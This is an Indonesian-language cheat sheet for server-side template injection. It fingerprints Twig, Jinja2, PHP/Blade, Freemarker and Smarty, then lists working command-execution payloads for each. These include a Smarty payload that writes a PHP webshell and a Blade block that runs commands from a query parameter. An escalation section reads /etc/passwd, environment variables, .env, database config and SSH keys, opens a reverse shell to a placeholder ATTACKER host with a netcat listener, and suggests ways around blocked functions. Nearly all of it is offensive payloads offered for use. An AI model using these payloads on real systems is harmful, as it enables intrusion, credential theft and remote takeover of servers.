# Payload SSTI per mesin + eskalasi

## Fingerprint dulu (jangan tebak)
| Uji | Twig | Jinja2 | PHP eval/Blade | Freemarker | Smarty |
|---|---|---|---|---|---|
| `{{7*7}}` | 49 | 49 | 49 | 49 | 49 |
| `{{7*'7'}}` | 49 | 7777777 | 49 | error | error |
| `{{_self}}` | objek Twig | error | error | error | error |
| `${7*7}` | — | — | — | 49 | — |
| `{7*7}` | — | — | — | — | 49 |

## Eksekusi
- PHP / Blade `{!! !!}` / `{{ }}` (eval):
  `{{ system('id') }}` · `{!! shell_exec('id;uname -a') !!}` ·
  `{{ implode(PHP_EOL, array_slice(file('/etc/passwd'),0,5)) }}` ·
  `@php echo shell_exec($_GET['c']); @endphp`
- Twig (CVE-2026-4257 / EDB-52564):
  `{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}` ·
  `{{['id']|map('system')|join}}` · `{{['id']|filter('system')|join}}` ·
  `{{['id','whoami']|map('shell_exec')|join('|')}}`
- Jinja2:
  `{{ cycler.__init__.__globals__.os.popen('id').read() }}` ·
  `{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}` ·
  `{{ lipsum.__globals__['os'].popen('id').read() }}` ·
  `{{ ''.__class__.__mro__[1].__subclasses__() }}` (cari `subprocess.Popen`)
- Freemarker: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`
- Smarty: `{php}echo shell_exec('id');{/php}` · `{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']);",self::clearConfig())}`

## Eskalasi
1. Identitas: `id`, `uname -a`, `hostname`, `cat /etc/passwd` (bukti dampak, bukan sekadar echo).
2. Kredensial: `env`, `cat .env`, `cat config/database.php`, `ls -la ~/.ssh`.
3. Egress/revshell: `curl -s -m3 -o /dev/null -w OK%{http_code} https://example.com` lalu
   `bash -c 'bash -i >& /dev/tcp/ATTACKER/9001 0>&1'` dengan `nc -lvnp 9001`.
4. Bila `system` diblokir: coba `passthru`, `popen`, `proc_open`, `mail`/`putenv` trik, atau `assert`.
5. Twig sandbox ketat: `{{ dump() }}` untuk bocor objek, lalu rantai `_self.env` / `Twig\Extension\CoreExtension`.

## Encoding
Selalu `curl -G --data-urlencode "tpl=<payload>"`. `%7B%7B7*7%7D%7D` bila lewat URL manual;
`+` untuk spasi, `%27` untuk kutip tunggal di query string.
